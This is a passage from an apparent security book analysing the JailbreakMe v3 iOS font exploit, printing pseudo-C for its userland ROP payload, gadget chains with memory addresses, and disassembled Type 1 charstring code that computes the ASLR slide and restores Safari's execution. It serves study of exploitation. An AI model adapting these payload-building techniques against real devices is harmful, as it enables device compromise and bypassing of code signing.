
Some of them are particularly useful to understand how the ROP payload works.

You can find a detailed explanation of the exploit at http://esec-lab.sogeti.com/post/Analysis-of-the-jailbreakme-v3-font-exploit. Here we focus on the components that are of interest for the subject. The two routines responsible for writing the payload to memory are routine 8 and routine 9, depending on the iPhone model. A number of auxiliary routines are used:

- Routines 4, 5, and 7 push values onto the stack, taking into consideration the ASLR slide.
- Routine 6 pushes a dword added to a stack offset obtained in the exploitation phase.
- Routines 20 and 21 add or subtract values pushed onto the stack.
- Routine 24 saves a value pushed onto the stack to an attacker-controlled location.
- Routine 25 pushes onto the stack an address stored in an attacker-controlled location.

With this information in mind, it is now possible to explain what the shellcode does. The ROP payload in userland roughly performs the following operation in pseudo-C:

```
mach_port_t self = mach_task_self();
lock(addr, 0x40);
match = IOServiceMatching("AppleRGBOUT");
IOKitWaitQuiet(0, 0);
amatch = IOServiceGetMatchingService(0, match);
IOServiceOpen(amatch, self, 0, &connect);
IOConnectCallsScalarMethod(connect, 21, callback, 2, 0, 0);
IOConnectCallsStructMethod(connect, 5, kpayload, 0x8b, 0, 0);
IOServiceClose(connect);
munlock(addr, 0x40);
void *locutsupr = malloc(0x8590);
zlib_uncompress(locutsupr, 0x8590, locutussource, 0x30eb);
fd = open("/tmp/locutus", O_WRONLY | O_CREAT | O_TRUNC, 0755);
write(fd, locutsupr, 0x8590);
close(fd);
posix_spawn(0, "/tmp/locutus", 0, 0, NULL, NULL);
// this will resume the execution r0 = 1337;
sp = crafted_offset;
```

What this code does first is map a ROP kernel-land shellcode (kpayload) at a specific address. Afterward, it locates the AppleRGBOUT IOKit service and triggers the vulnerability in the module with the two IOConnectCall functions. At this point the kernel shellcode is executed. This shellcode is again ROP, and it will disable a number of protections, including code signing, so that later on when the execution goes back to userland, the locutus application can run. In fact, the shellcode then continues by unmapping the shellcode, decompressing the locutus binary, writing it to a file, and spawning it.

Finally, to avoid crashing MobileSafari, the execution is restored by carefully setting the stack pointer to a safe location and r0 to a value that represents the return value of the vulnerable function.

Analyzing the entire ROP payload would take an entire chapter for its size and complexity. Therefore, we focus only on some specific gadgets and recurring patterns in it.

First of all, the entire payload is written using Python code that wraps the necessary gadgets. Therefore, there is a high density of repetitive instructions in the resulting shellcode. Without a doubt, the most used and interesting one is the gadget used to call a function. The following gadgets correspond to this C function call, which is used quite frequently in the payload for debugging purposes:

```
char *str;
fprintf(stderr, "Result for %s was 0x%x\n", str);
// /r7 starts with a pop{r4, r7, pc}
0x1e9c // /r4, this is an address that will be adjusted with the infoleak
0x0 // /r7
0x3002b379 // /pc, this does: ldr r0, [r0, #0] pop{r7, pc}
0x0 // /r7
0x32882613 // /pc, this does: str r0, [r4, #0] pop{r4, pc}
0x1e4c // /r4, this address will be adjusted with the infoleak
0x32882613 // /pc, this does: str r0, [r4, #0] pop{r4, pc}
0x32c292fd // /r4, address of fprintf
0x10f57538 // /pc, this does: pop {r0, r1, r2, r3, pc}
0x3e810084 // /r0, address of __stderrp
0x1eeec8 // /r1, address adjusted with the infoleak
0x1eee08 // /r2, address adjusted with the infoleak
0x0 // /r3
0x3002b379 // /pc, this does: ldr r0, [r0, #0] pop{r7, pc}
0x1ed4d8 // /r7, adjusted with the infoleak
0x3001a899 // /pc, this does: blx r4 sub sp, r7, #4 pop{r4, r7, pc}
0x332a6129 // /r4, address of mach_task_self
0x1e4c // /r7, adjusted with the infoleak
0x3001a849 // /pc, this does: blx r4 sub sp, r7, #4 pop{r4, r7, pc}
```

For the most part, the rest of the code is nothing too complex and it makes a huge use of the previously demonstrated pattern to perform function invocation. The other two relevant parts of the shellcode are the beginning and the end, where the ASLR delta is computed and the execution is restored, respectively.

The T1 routine responsible for writing the payload executes the following instructions at the beginning:

```
0x00000000 8c push 0x1
0x00000001 8c push 0x1
0x00000002 a4 push 0x19
0x00000003 0c 10 callothersub #25 nargs=1;
get_buildchar top[0] = decoder->buildchar[idx];
```

This sequence simply pushes in reverse order the routine number, 0x19, the number of parameters, 0x1, and the parameter to pass to the function. The function pushes onto the stack the address of the C function T1_Parse_Glyph, leaked with the exploit. Later, the following code is executed:

```
0x00000005 ff 33 73 f6 41 push 0x3373f641
0x0000000c 8d push 0x2
0x0000000d a0 push 0x15
0x0000000e 0c 10 callothersub #21 nargs=2;
substr top[0] -= top[1]; top++
```

Routine 21 takes the two values pushed onto the stack (the address of the T1_Parse_Glyph function found in-memory and the original address of the same function found inside the library) and pushes the difference between the two that will be stored later in an attacker-controlled location with the following code:

```
0x00000010 8c push 0x1
0x00000011 8d push 0x2
0x00000012 a3 push 0x18
0x00000013 0c 10 callothersub #24 nargs=2;
set_buildchar decoder->buildchar[idx] = top[0];
```

This location that now contains the ASLR delta is used by routines 4, 5, and 7 to correctly relocate the rest of the payload. The next step is to calculate the address of a specific gadget that increments the stack pointer. This is done with the following code:

```
0x00000015 8b push 0x0
0x00000016 ff 32 87 9f 4b push 0x32879f4b
0x0000001d 8c push 0x1
0x0000001e 8c push 0x1
0x0000001f a4 push 0x19
0x00000020 0c 10 callothersub #25 nargs=1;
get_buildchar top[0] = decoder->buildchar[idx];
0x00000022 8d push 0x2
0x00000023 9f push 0x14
0x00000024 0c 10 callothersub #20 nargs=2;
add top[0] += top[1]; top++
0x00000026 0c 21 op_setcurrentpoint ; top -= 2; x=top[0];
y=top[1]; decoder->flex_state=0
```

The gadget stored in memory is the first one executed and performs the following operation:

```
add sp, #320
pop {r4, r5, pc}
```

The next code snippet pushes onto the stack three dwords necessary for the preceding gadget to work:

```
0x00000028 8b push 0x0
0x00000029 8f push 0x4
0x0000002a 0a callsubr #04 ; subr_put_dword
0x0000002b 8b push 0x0
0x0000002c 8f push 0x4
0x0000002d 0a callsubr #04 ; subr_put_dword
0x0000002e 30 00 5c bd push 0x3005cbd
0x00000032 ff 00 05 00 00 push 0x5
0x00000033 ff 00 05 00 00 push 0x5
0x00000038 0a callsubr #05 ; subr_put_dword_adjust_lib
```

This code effectively pushes onto the stack the following dwords:

- 0x0
- 0x0
- 0x3005cbd + ASLR offset

From there, the stack pointer is adjusted once again and the rest of the ROP payload is executed. The final part of the payload sets the register R0 to 1337 and then sets the stack pointer to a location that allows the attacker to resume execution:

```
0x00000aff ff 10 00 05 39 push 0x10000539
0x00000b04 ff 10 00 00 00 push 0x10000000
0x00000b09 ff 00 02 00 00 push 0x2
0x00000b0e ff 15 00 00 push 0x15
0x00000b13 0c 10 callothersub #21 nargs=2;
subtract [top-0] = top[1]; top++
```

Because some values cannot be pushed onto the application stack, a trick is used. This trick consists of subtracting two legal values to leave on the stack the one requested. In the previous code, 0x10000539 and 0x10000000 are passed as parameters for function 21. The result of the subtraction is pushed onto the stack, that being 1337. The payload then stores 1337 into R0 by the means of the gadget located at 0x3005e97:

```
0x00000b17 8b push 0x0
0x00000b18 8f push 0x4
0x00000b19 0a callsubr #04 ; subr_put_dword
0x00000b1a ff 30 00 5e 97 push 0x3005e97
0x00000b1f ff 00 05 00 00 push 0x5
0x00000b24 0a callsubr #05 ; subr_put_dword_adjust_lib
```

At this point the only part of the payload missing is to set the stack pointer to a safe location that will not crash the browser:

```
0x00000b25 8b push 0x0
0x00000b26 8f push 0x4
0x00000b27 0a callsubr #04 ; subr_put_dword
```
